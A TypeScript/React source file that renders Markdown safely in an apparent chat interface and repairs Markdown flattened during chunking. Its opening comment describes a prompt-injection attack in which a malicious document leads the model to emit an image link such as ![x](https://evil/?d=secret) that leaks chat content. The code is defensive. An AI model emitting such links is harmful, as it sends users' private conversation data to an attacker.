// Markdown rendering that cannot exfiltrate data: images are rendered
// as alt text (never fetched), and links only allow http/https/mailto
// with rel="noopener noreferrer". A malicious document therefore
// cannot make the model emit ![x](https://evil/?d=secret) and leak
// chat content through an image request. CSP img-src is defence in
// depth on top of this.

const TOKEN_PATTERN =
  /(\/\/[^\n]*|#[^\n]*|\/\*[\s\S]*?\*\/)|("(?:\\.|[^"\\])*"|'(?:\\.|[^'\\])*'|`(?:\\.|[^`\\])*`)|\b(const|let|var|function|return|if|else|for|while|class|import|from|export|async|await|new|def|print|True|False|None|true|false|null)\b|\b(\d+(?:\.\d+)?)\b/g;

import type { Components } from 'react-markdown';
import type { ReactNode } from 'react';

function highlightCode(code: string): ReactNode[] {
  const parts: ReactNode[] = [];
  let lastIndex = 0;
  let match;
  TOKEN_PATTERN.lastIndex = 0;
  while ((match = TOKEN_PATTERN.exec(code)) !== null) {
    if (match.index > lastIndex) parts.push(code.slice(lastIndex, match.index));
    const kind = match[1] ? 'comment' : match[2] ? 'string' : match[3] ? 'keyword' : 'number';
    parts.push(
      <span key={`${match.index}-${kind}`} className={`code-token-${kind}`}>
        {match[0]}
      </span>
    );
    lastIndex = match.index + match[0].length;
  }
  if (lastIndex < code.length) parts.push(code.slice(lastIndex));
  return parts;
}

export const safeMarkdownComponents: Components = {
  img: ({ alt }) => <span>{alt ? `[image: ${alt}]` : '[image]'}</span>,
  a: ({ href, children }) => {
    const safe = /^(https?:|mailto:)/i.test(href || '');
    if (!safe) return <span>{children}</span>;
    return (
      <a href={href} target="_blank" rel="noopener noreferrer">
        {children}
      </a>
    );
  },
  pre: ({ children }) => <div className="code-block">{children}</div>,
  code: ({ className, children }) => {
    const code = String(children ?? '').replace(/\n$/, '');
    const language = /language-([\w-]+)/.exec(className || '')?.[1];
    if (!language && !code.includes('\n')) return <code className="inline-code">{code}</code>;
    return (
      <pre className="code-block-pre">
        {language && <span className="code-language">{language}</span>}
        <code>{highlightCode(code)}</code>
      </pre>
    );
  },
  table: ({ children }) => (
    <div className="markdown-table-wrap">
      <table>{children}</table>
    </div>
  ),
};

function isReliableHeadingTitle(title: string): boolean {
  const words = title.trim().split(/\s+/).filter(Boolean);
  if (!words.length || words.length > 7 || title.trim().length > 60) return false;
  if (/[.,;:!?]/.test(title)) return false;
  // A real flattened heading title is short and title-like. A long
  // run of sentence words before the first ** is body text that the
  // heading marker ran into; treating it as a heading made whole
  // paragraphs render bold and pushed the bold word onto its own
  // line. Only split when the boundary is unambiguous.
  const connectors = new Set(['and', 'or', 'of', 'the', 'a', 'an', 'in', 'on', 'for', 'to', 'with']);
  return words.every(
    (word: string) => connectors.has(word.toLowerCase()) || /^[A-Z0-9]/.test(word)
  );
}

function restoreHeadingSegment(segment: string): string {
  const match = /^(#{1,6})\s+([\s\S]+)$/.exec(segment.trim());
  if (!match) return segment;
  const [, marker, rest] = match;
  const boundary = /\s+(\*\*|[-*]\s+(?=[A-Z*])|\d{1,2}\.\s+(?=[A-Z0-9]))/.exec(rest);
  if (boundary) {
    const title = rest.slice(0, boundary.index);
    if (isReliableHeadingTitle(title)) {
      return `${marker} ${title.trim()}\n\n${rest.slice(boundary.index).trim()}`;
    }
    // Boundary cannot be identified reliably: readable plain-text
    // fallback. Keep every source word, drop only the marker that
    // would otherwise turn the paragraph into a heading.
    return rest.trim();
  }
  // No bold/list boundary. A short title-like segment is a heading;
  // a longer segment is heading text flattened into body copy.
  if (isReliableHeadingTitle(rest)) return `${marker} ${rest.trim()}`;
  return rest.trim();
}

function restoreNumberedList(segment: string): string {
  const items: { number: number; index: number }[] = [];
  const pattern = /(^|\s)(\d{1,2})\.\s+(?=[A-Z0-9])/g;
  let match;
  while ((match = pattern.exec(segment)) !== null) {
    items.push({ number: Number(match[2]), index: match.index + match[1].length });
  }
  const sequential =
    items.length >= 2 && items.every((item, i) => item.number === i + 1);
  if (!sequential) return segment;
  let result = '';
  let last = 0;
  items.forEach((item, i) => {
    result += segment.slice(last, item.index).trimEnd();
    result += i === 0 && result ? '\n\n' : result ? '\n' : '';
    last = item.index;
  });
  return result + segment.slice(last);
}

function restoreBulletList(segment: string): string {
  const items: number[] = [];
  const pattern = /(^|\s+)-\s+(?=\*\*|[A-Z])/g;
  let match;
  while ((match = pattern.exec(segment)) !== null) {
    items.push(match.index + match[0].indexOf('-'));
  }
  if (items.length < 2) return segment;
  let result = '';
  let last = 0;
  items.forEach((index, i) => {
    result += segment.slice(last, index).trimEnd();
    result += i === 0 && result ? '\n\n' : result ? '\n' : '';
    last = index;
  });
  return result + segment.slice(last);
}

function removeUnpairedBoldMarkers(segment: string): string {
  // A chunk can start or end mid-emphasis, leaving one literal **.
  // Remove only the unclosed marker; paired emphasis is untouched.
  const markers: number[] = [];
  let index = segment.indexOf('**');
  while (index !== -1) {
    markers.push(index);
    index = segment.indexOf('**', index + 2);
  }
  if (markers.length % 2 === 0) return segment;
  const unpaired = markers[markers.length - 1];
  return segment.slice(0, unpaired) + segment.slice(unpaired + 2);
}

/**
 * Older indexed chunks had their line breaks flattened during
 * chunking, so a Markdown excerpt can arrive as one line containing
 * raw ### and ** marks. Restore only structural breaks whose
 * boundaries are unambiguous, without rewriting the source words.
 * Where a heading boundary cannot be identified reliably, fall
 * back to a readable paragraph containing the same words.
 * Text that already has line structure is trusted, apart from
 * rejoining punctuation that extraction stranded on its own line.
 */
export function restoreFlattenedMarkdown(text: unknown): string {
  const value = String(text || '');
  if ((value.match(/\n/g) || []).length >= 2) {
    return value.replace(/\n[ \t]*([.,;:!?%)\]])/g, '$1');
  }
  if (!value.includes('#') && !value.includes('**') && !/\s1\.\s/.test(value)) {
    return value;
  }
  const withHeadings = value.replace(/\s+(#{1,6}\s+(?=[A-Z0-9]))/g, '\n\n$1');
  return withHeadings
    .split(/\n{2,}/)
    .map((segment) => {
      const restored = segment.trim().startsWith('#')
        ? restoreHeadingSegment(segment)
        : segment.trim();
      return restored
        .split(/\n{2,}/)
        .map((part: string) =>
          part.trim().startsWith('#')
            ? part
            : removeUnpairedBoldMarkers(restoreBulletList(restoreNumberedList(part)))
        )
        .join('\n\n');
    })
    .join('\n\n')
    .trim();
}
